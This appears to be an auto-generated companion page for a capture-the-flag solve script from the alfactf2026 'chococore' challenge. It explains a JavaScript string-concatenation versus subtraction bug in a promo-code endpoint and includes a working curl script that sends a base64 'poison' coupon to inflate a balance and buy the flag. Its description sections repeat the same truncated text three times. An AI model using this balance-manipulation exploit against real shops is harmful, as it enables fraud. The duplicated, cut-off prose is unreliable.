# solve

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-88C587850EFF41E4`
> Repository: AirP0WeR/alfactf2026-writeups
> Original path: chococore/solve/solve.sh
> Source: https://github.com/AirP0WeR/alfactf2026-writeups/blob/102afb85e54e110ec842c864da9b7dbde45dfe9f/chococore/solve/solve.sh
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

!/usr/bin/env bash chococore exploit.  Root cause: src/app/api/promocode/route.ts mixes JS string concatenation and numeric subtraction.  session.balance += promo.amount; try { ...validate... } catch { session.balance -= promo.amount; return error; } finally { updateSessionBalance(sessionId, session.balance); }  When `promo.amount` is a STRING and `session.balance` is non-zero, the `+=` is string concatenation while `-=` is numeric subtraction. Example with balance=5000 and amount="1": 5000 += "1"   -> "50001"   (string) "50001" -= "1" -> 50000    (number) The `finally` block persists 50000.  Steps: 1. Bootstrap session. 2. Redeem TREAT5000 normally  -> balance = 5000. 3. Send poison promo {"amount":"1","coupon":"x"} -> validation throws (amount typeof 'string') -> catch subtracts numerically -> balance = 50000. 4. Add flag chocolate to cart. 5. /api/checkout: 50000 >= 31337 -> order pla

## Concept

!/usr/bin/env bash chococore exploit.  Root cause: src/app/api/promocode/route.ts mixes JS string concatenation and numeric subtraction.  session.balance += promo.amount; try { ...validate... } catch { session.balance -= promo.amount; return error; } finally { updateSessionBalance(sessionId, session.balance); }  When `promo.amount` is a STRING and `session.balance` is non-zero, the `+=` is string concatenation while `-=` is numeric subtraction. Example with balance=5000 and amount="1": 5000 += "1"   -> "50001"   (string) "50001" -= "1" -> 50000    (number) The `finally` block persists 50000.  Steps: 1. Bootstrap session. 2. Redeem TREAT5000 normally  -> balance = 5000. 3. Send poison promo {"amount":"1","coupon":"x"} -> validation throws (amount typeof 'string') -> catch subtracts numerically -> balance = 50000. 4. Add flag chocolate to cart. 5. /api/checkout: 50000 >= 31337 -> order pla

## Objective

Use the documented solve script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solve
- miscellaneous

## Tools

curl

## Phases

### analysis: Review the documented script

!/usr/bin/env bash chococore exploit.  Root cause: src/app/api/promocode/route.ts mixes JS string concatenation and numeric subtraction.  session.balance += promo.amount; try { ...validate... } catch { session.balance -= promo.amount; return error; } finally { updateSessionBalance(sessionId, session.balance); }  When `promo.amount` is a STRING and `session.balance` is non-zero, the `+=` is string concatenation while `-=` is numeric subtraction. Example with balance=5000 and amount="1": 5000 += "1"   -> "50001"   (string) "50001" -= "1" -> 50000    (number) The `finally` block persists 50000.  Steps: 1. Bootstrap session. 2. Redeem TREAT5000 normally  -> balance = 5000. 3. Send poison promo {"amount":"1","coupon":"x"} -> validation throws (amount typeof 'string') -> catch subtracts numerically -> balance = 50000. 4. Add flag chocolate to cart. 5. /api/checkout: 50000 >= 31337 -> order pla

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve

Run the documented solve script with challenge-specific values.

```bash
#!/usr/bin/env bash
# chococore exploit.
#
# Root cause: src/app/api/promocode/route.ts mixes JS string concatenation and
# numeric subtraction.
#
#     session.balance += promo.amount;
#     try { ...validate... }
#     catch { session.balance -= promo.amount; return error; }
#     finally { updateSessionBalance(sessionId, session.balance); }
#
# When `promo.amount` is a STRING and `session.balance` is non-zero, the `+=`
# is string concatenation while `-=` is numeric subtraction. Example with
# balance=5000 and amount="1":
#     5000 += "1"   -> "50001"   (string)
#     "50001" -= "1" -> 50000    (number)
# The `finally` block persists 50000.
#
# Steps:
#   1. Bootstrap session.
#   2. Redeem TREAT5000 normally  -> balance = 5000.
#   3. Send poison promo {"amount":"1","coupon":"x"}
#      -> validation throws (amount typeof 'string') ->
#         catch subtracts numerically -> balance = 50000.
#   4. Add flag chocolate to cart.
#   5. /api/checkout: 50000 >= 31337 -> order placed.
#   6. /api/completed returns the flag.

set -euo pipefail

ROOT=/Users/airp0wer/Projects/alfa-ctf-2026/tasks-2026/chococore
ART=$ROOT/artifacts
BASE=https://chococore-h7arfq5w.alfactf.ru
COOKIES=$ROOT/solve/cookies.txt

mkdir -p "$ART"
: > "$COOKIES"

UA='Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 chococore-solver'

call() {
  curl -sS --http2 -4 --max-time 30 \
    --retry 5 --retry-all-errors --retry-delay 3 \
    -A "$UA" \
    -b "$COOKIES" -c "$COOKIES" "$@"
}

echo "[+] bootstrap session"
call "$BASE/api/session" | tee "$ART/01_session.json"; echo

# Step 2: legit TREAT5000 redemption -> balance=5000
LEGIT_B64=$(printf '%s' '{"amount":5000,"coupon":"TREAT5000"}' | base64 | tr -d '\n')
echo "[+] redeem TREAT5000 (b64: $LEGIT_B64)"
call -X POST -H 'Content-Type: application/json' \
  -d "{\"code\":\"$LEGIT_B64\"}" \
  "$BASE/api/promocode" | tee "$ART/02_redeem.json"; echo

# Step 3: poison with STRING amount -> string concat then numeric subtract
POISON_B64=$(printf '%s' '{"amount":"1","coupon":"x"}' | base64 | tr -d '\n')
echo "[+] poison (b64: $POISON_B64)"
call -X POST -H 'Content-Type: application/json' \
  -d "{\"code\":\"$POISON_B64\"}" \
  "$BASE/api/promocode" | tee "$ART/03_poison.json"; echo

echo "[+] session after poison"
call "$BASE/api/session" | tee "$ART/04_session_after_poison.json"; echo

echo "[+] add flag to cart"
call -X POST -H 'Content-Type: application/json' \
  -d '{"chocolateId":"flag","quantity":1}' \
  "$BASE/api/cart" | tee "$ART/05_cart.json"; echo

echo "[+] checkout"
call -X POST -H 'Content-Type: application/json' \
  -d '{}' \
  "$BASE/api/checkout" | tee "$ART/06_checkout.json"; echo

echo "[+] fetch completed order"
call "$BASE/api/completed" | tee "$ART/07_completed.json"; echo

echo
echo "[+] flag candidates:"
grep -oE 'alfa\{[^}]+\}' "$ART/07_completed.json" || echo "no flag found"
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `AirP0WeR/alfactf2026-writeups`
- Path: `chococore/solve/solve.sh`
- Commit: `102afb85e54e110ec842c864da9b7dbde45dfe9f`
- URL: https://github.com/AirP0WeR/alfactf2026-writeups/blob/102afb85e54e110ec842c864da9b7dbde45dfe9f/chococore/solve/solve.sh

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
